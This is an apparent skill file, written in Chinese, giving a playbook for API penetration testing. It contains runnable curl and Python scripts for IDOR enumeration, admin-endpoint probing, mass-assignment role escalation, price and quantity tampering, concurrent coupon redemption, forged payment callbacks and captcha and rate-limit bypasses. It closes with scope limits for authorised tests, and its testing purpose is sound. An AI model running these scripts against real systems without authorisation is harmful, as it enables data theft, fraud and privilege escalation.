---
name: api-testing-playbook
description: "API 测试实战手册：从接口测绘到越权矩阵到业务逻辑缺陷。含接口表提取、鉴权模型判定、IDOR 横向纵向越权批量检测、mass assignment、改价与并发核销、限流绕过、判定树和常见坑。带可直接跑的脚本。"
version: 1.0.0
license: MIT
---

> **sec-skills / playbooks** — API 测试 80% 的洞在"鉴权"和"业务逻辑"，不在注入。

# API 测试 — 操作手册

## 用在哪

目标是前后端分离的应用（SPA / 小程序 / App / 开放 API）。你手里有接口列表，要系统性找越权和逻辑缺陷。

**不适用**：纯 SSR 传统站（走 sqli/xss playbook）。

## 0. 前置

```bash
mkdir -p api/{endpoints,scripts,evidence}
```

必须准备**两个账号**（A 和 B）：
- A：你的主测试账号
- B：另一个正常账号（用于横向越权对比）

两个账号的 token/cookie 都要拿到。没有 B 账号，横向越权测不了。

```bash
# 存 token
echo "A_TOKEN=xxx" > .env
echo "B_TOKEN=yyy" >> .env
source .env
```

## 1. 接口测绘

### 1.1 从流量拿（最全）

```bash
# 浏览器 F12 → Network → 操作页面 → 右键 Save all as HAR
# 或 Burp → 抓包 → 导出
# 从 HAR 提取所有接口
python3 - <<'EOF'
import json
har = json.load(open('traffic.har'))
seen = set()
for e in har['log']['entries']:
    u = e['request']['url']
    m = e['request']['method']
    key = f"{m} {u.split('?')[0]}"
    if key not in seen:
        seen.add(key)
        print(key)
EOF
```

### 1.2 从 JS bundle 扒（SPA 必做）

```bash
# 下载所有 JS
grep -oE 'src="[^"]*\.js[^"]*"' index.html | cut -d'"' -f2 > js.txt

# 从 JS 里提取 API 路径
cat js.txt | while read u; do
  curl -s "$u" | grep -oE '"/[a-zA-Z0-9_/-]+"' 
done | tr -d '"' | sort -u > endpoints/from-js.txt
```

更彻底：`katana -u https://t -jc -d 3` 或用 `jsluice`。

### 1.3 从文档拿

```
/swagger-ui.html
/swagger/v1/swagger.json
/openapi.json
/api-docs
/v2/api-docs
/graphql（introspection）
```

```bash
# Swagger 直接拉完整接口表
curl -s "https://t/v3/api-docs" | python -m json.tool > endpoints/swagger.json
# 提取路径
python3 -c "import json;d=json.load(open('endpoints/swagger.json'));[print(m.upper(),p) for p,v in d['paths'].items() for m in v]"
```

## 2. 鉴权模型判定

先搞清楚它用什么认证，才能测绕过。

```bash
# 看登录后的响应头
curl -sI https://t/api/me -H "Authorization: Bearer $A_TOKEN"

# 看 cookie 属性
curl -sI https://t/api/login -d 'u=a&p=b' | grep -i set-cookie
```

| 载体 | 特征 | 测试方向 |
|---|---|---|
| Cookie (session) | `Set-Cookie: sid=...` | CSRF、cookie 固定、SameSite |
| JWT | `eyJ...` 三段 | alg=none、弱密钥、kid 注入 |
| Bearer opaque | 随机串 | 长度暴力、可预测性 |
| API Key | header/query 里的 key | 泄露（JS/日志）、越权 |
| OAuth token | access_token + refresh | scope 越权、redirect_uri |

### 2.1 无 token 访问

```bash
# 每个接口都试一遍
for ep in $(cat endpoints/all.txt); do
  code=$(curl -s -o /dev/null -w "%{http_code}" "https://t$ep")
  [ "$code" = "200" ] && echo "NOAUTH $ep"
done
```

200 = 未授权访问。

### 2.2 无效 token

```bash
curl -s -o /dev/null -w "%{http_code}\n" https://t/api/me \
  -H "Authorization: Bearer invalidtoken123"
# 返回 200 = 鉴权没生效
```

## 3. 越权矩阵（重点）

### 3.1 横向越权（IDOR）

A 和 B 是两个同权限用户。用 A 的 token 访问 B 的资源。

```bash
# 1. B 账号创建资源，记下 ID
B_ID=$(curl -s https://t/api/orders -H "Authorization: Bearer $B_TOKEN" \
  -H "Content-Type: application/json" -d '{"item":"x"}' | jq -r '.id')

# 2. 用 A 的 token 访问 B 的资源
curl -s https://t/api/orders/$B_ID -H "Authorization: Bearer $A_TOKEN"
# 返回 200 + B 的数据 = 横向越权
```

批量测（枚举 ID）：

```bash
for id in $(seq 1 100); do
  code=$(curl -s -o /dev/null -w "%{http_code}" \
    "https://t/api/orders/$id" -H "Authorization: Bearer $A_TOKEN")
  [ "$code" = "200" ] && echo "IDOR /api/orders/$id"
done
```

**ID 类型决定难度**：
- 自增数字 → 直接枚举
- UUID → 从响应里收集（列表接口、分享链接、日志）
- 哈希 → 可能可预测（MD5(id)）

### 3.2 纵向越权（提权）

普通用户访问管理员接口。

```bash
# 收集到的 admin 接口，用普通用户 token 打
for ep in /api/admin/users /api/admin/config /api/admin/delete; do
  code=$(curl -s -o /dev/null -w "%{http_code}" "https://t$ep" \
    -H "Authorization: Bearer $A_TOKEN")
  echo "$code $ep"
done
# 200 = 纵向越权；403 = 鉴权正常
```

### 3.3 越权矩阵表

对每个资源 × 每个操作（CRUD）填表：

| 资源 | 读自己 | 读他人 | 改自己 | 改他人 | 删自己 | 删他人 |
|---|---|---|---|---|---|---|
| /orders | ✅ | ❓ | ✅ | ❓ | ✅ | ❓ |
| /profile | ✅ | ❓ | ✅ | ❓ | — | — |

`❓` 逐个用 A token 打 B 的资源验证。

### 3.4 参数替换法

接口用 `user_id` 参数时，直接换：

```bash
# 正常
curl -s "https://t/api/profile?user_id=100" -H "Authorization: Bearer $A_TOKEN"
# 换 B 的
curl -s "https://t/api/profile?user_id=101" -H "Authorization: Bearer $A_TOKEN"
```

有些接口从 token 里取 user_id（安全），有些从参数取（不安全）。逐个试。

## 4. Mass Assignment（批量赋值）

后端把请求 JSON 直接映射到对象，多传的字段会被写入。

```bash
# 正常注册
curl -s https://t/api/register -d '{"username":"a1","password":"p"}'

# 多传敏感字段
curl -s https://t/api/register -d '{"username":"a2","password":"p","role":"admin","is_admin":true,"balance":999999,"verified":true}'

# 改资料时
curl -s -X PUT https://t/api/profile -H "Authorization: Bearer $A_TOKEN" \
  -d '{"nickname":"x","role":"admin","permissions":["*"]}'
```

常见敏感字段名：

```
role role_id is_admin admin isAdmin type level
balance credit points gold vip is_vip verified email_verified
status enabled active approved created_at id user_id owner_id
password password_hash secret token
```

判定：注册后再查一次自己的信息，`role` 变成 admin 就是中招。

## 5. 业务逻辑

### 5.1 改价

```bash
# 正常下单
curl -s https://t/api/order -H "Authorization: Bearer $A_TOKEN" \
  -d '{"sku":"A1","qty":1,"price":100}'

# 改价（三种）
-d '{"sku":"A1","qty":1,"price":0}'        # 0 元
-d '{"sku":"A1","qty":1,"price":-100}'     # 负数（可能变充值）
-d '{"sku":"A1","qty":1,"price":0.01}'     # 一分钱
```

如果 price 是服务端算的（不从客户端取），改不动。要测的是"哪些字段客户端能控制"。

### 5.2 数量与精度

```bash
# 数量负数（退款逻辑可能反向）
-d '{"sku":"A1","qty":-1,"price":100}'

# 超大数（溢出）
-d '{"sku":"A1","qty":99999999999999999999,"price":1}'

# 高精度小数（精度尾差）
-d '{"sku":"A1","qty":0.0000001,"price":1}'
```

### 5.3 并发核销（优惠券/积分/库存）

同一张券并发用两次：

```python
import asyncio, aiohttp

TOKEN = "xxx"
URL = "https://t/api/coupon/use"
BODY = {"coupon_id": "C123"}

async def use(session, i):
    async with session.post(URL, json=BODY,
                            headers={"Authorization": f"Bearer {TOKEN}"}) as r:
        return r.status, await r.text()

async def main():
    async with aiohttp.ClientSession() as s:
        results = await asyncio.gather(*[use(s, i) for i in range(20)])
    ok = [r for r in results if r[0] == 200]
    print(f"成功 {len(ok)}/20")
    for r in results[:5]:
        print(r)

asyncio.run(main())
```

成功 >1 次 = 并发缺陷。

### 5.4 状态跳跃

订单状态机：待支付 → 已支付 → 已发货 → 已完成。跳过中间态：

```bash
# 直接调"确认收货"（跳过支付）
curl -s -X POST https://t/api/order/123/confirm -H "Authorization: Bearer $A_TOKEN"

# 直接调"退款"（未支付就退）
curl -s -X POST https://t/api/order/123/refund -H "Authorization: Bearer $A_TOKEN"
```

### 5.5 回调伪造

支付/短信回调没验签：

```bash
# 直接发"支付成功"回调
curl -s https://t/api/pay/callback -d '{"order_id":"123","status":"paid","amount":0}'
# 订单变已支付 = 回调无验签
```

验签绕过：
- 删掉 sign 字段
- sign 改空
- 用已知明文+签名做长度扩展
- 换算法（md5→空）

## 6. 批量与限流

### 6.1 批量注册

```bash
# 看有没有验证码/频控
for i in $(seq 1 20); do
  curl -s -o /dev/null -w "%{http_code} " https://t/api/register \
    -d "username=test$i&password=p&email=t$i@x.com"
done
```

20 个全 200 = 无限流，可批量养号。

### 6.2 用户枚举

登录/找回密码接口，通过响应差异判断用户是否存在：

```bash
# 存在的用户
curl -s https://t/api/login -d '{"u":"admin","p":"wrong"}'   # "密码错误"
# 不存在的
curl -s https://t/api/login -d '{"u":"nouser123","p":"wrong"}' # "用户不存在"
```

两种提示不同 = 可枚举。相同则安全（但可能通过响应时间区分）。

```bash
# 时间侧信道
for u in admin root test nouser123; do
  t=$(curl -s -o /dev/null -w "%{time_total}" https://t/api/login -d "{\"u\":\"$u\",\"p\":\"x\"}")
  echo "$u $t"
done
```

### 6.3 验证码绕过

```bash
# 1. 删掉验证码字段
-d '{"u":"a","p":"b"}'

# 2. 验证码为空
-d '{"u":"a","p":"b","captcha":""}'

# 3. 验证码复用（同一 code 用两次）
-d '{"u":"a","p":"b","captcha":"1234"}'
-d '{"u":"a","p":"b","captcha":"1234"}'

# 4. 验证码在响应里返回（前端校验）
curl -s https://t/api/captcha   # 看响应里有没有 code
```

## 7. 判定树

```
接口表拿到多少？
├─ < 20 → 从 JS/流量再挖，可能漏了
└─ 够 → 逐个测无 token 访问

有接口无 token 返回 200？
├─ 有 → 未授权，直接记，看数据敏感度
└─ 无 → 测横向越权

有 B 账号吗？
├─ 有 → 跑越权矩阵（第 3 节）
└─ 无 → 只能测纵向（普通 token 打 admin 接口）

越权都正常？
├─ 是 → 测 mass assignment（第 4 节）
└─ 否 → 记录，继续

业务有金额/积分/库存？
├─ 有 → 改价、负数、并发核销
└─ 无 → 测状态跳跃、回调伪造
```

## 8. 常见坑

| 现象 | 原因 | 处理 |
|---|---|---|
| 越权测不出 | ID 是 UUID 猜不到 | 从列表/分享链接收集真实 ID |
| 无 token 全 401 | 鉴权正常 | 测 token 解析（JWT alg=none） |
| mass assignment 写了没生效 | 后端有白名单 | 试不同字段名大小写/下划线 |
| 并发核销成功 1 次 | 有分布式锁 | 加大并发数或换时间窗口 |
| 改价无效 | 服务端重算 | 找"客户端传什么服务端信什么"的字段 |
| 限流测不出 | 按 IP 限 | 换 IP 或在限流窗口内快速打 |

## 9. 收尾

API 测试的报告用**表格**，比文字清楚：

```markdown
## 越权矩阵

| 接口 | 方法 | 越权类型 | 结果 | 证据 |
|---|---|---|---|---|
| /api/orders/{id} | GET | 横向 | 可读他人订单 | A token 读到 B 的订单#456 |
| /api/admin/users | GET | 纵向 | 普通用户可列全部用户 | 返回 1.2 万条 |
| /api/profile | PUT | mass assignment | role 可改 admin | 改后 /api/me 返回 role=admin |

## 业务逻辑

| 接口 | 缺陷 | 影响 |
|---|---|---|
| /api/order | price 客户端可控 | 0 元下单 |
| /api/coupon/use | 并发无锁 | 1 张券用 20 次 |
```

影响描述：

> 普通用户可通过 `PUT /api/profile` 传入 `role=admin` 将自己提升为管理员（mass assignment），随后调用 `/api/admin/*` 全部管理接口，包括导出全部用户数据。实测已将测试账号 A 提权，未做进一步操作。

## 边界

- 越权只读 3-5 条记录证明，不批量拖数据
- 并发核销用测试券，不碰真实优惠
- 提权后不做管理操作（改配置/删数据），只证明能访问
- 回调伪造用测试订单，不干扰真实交易
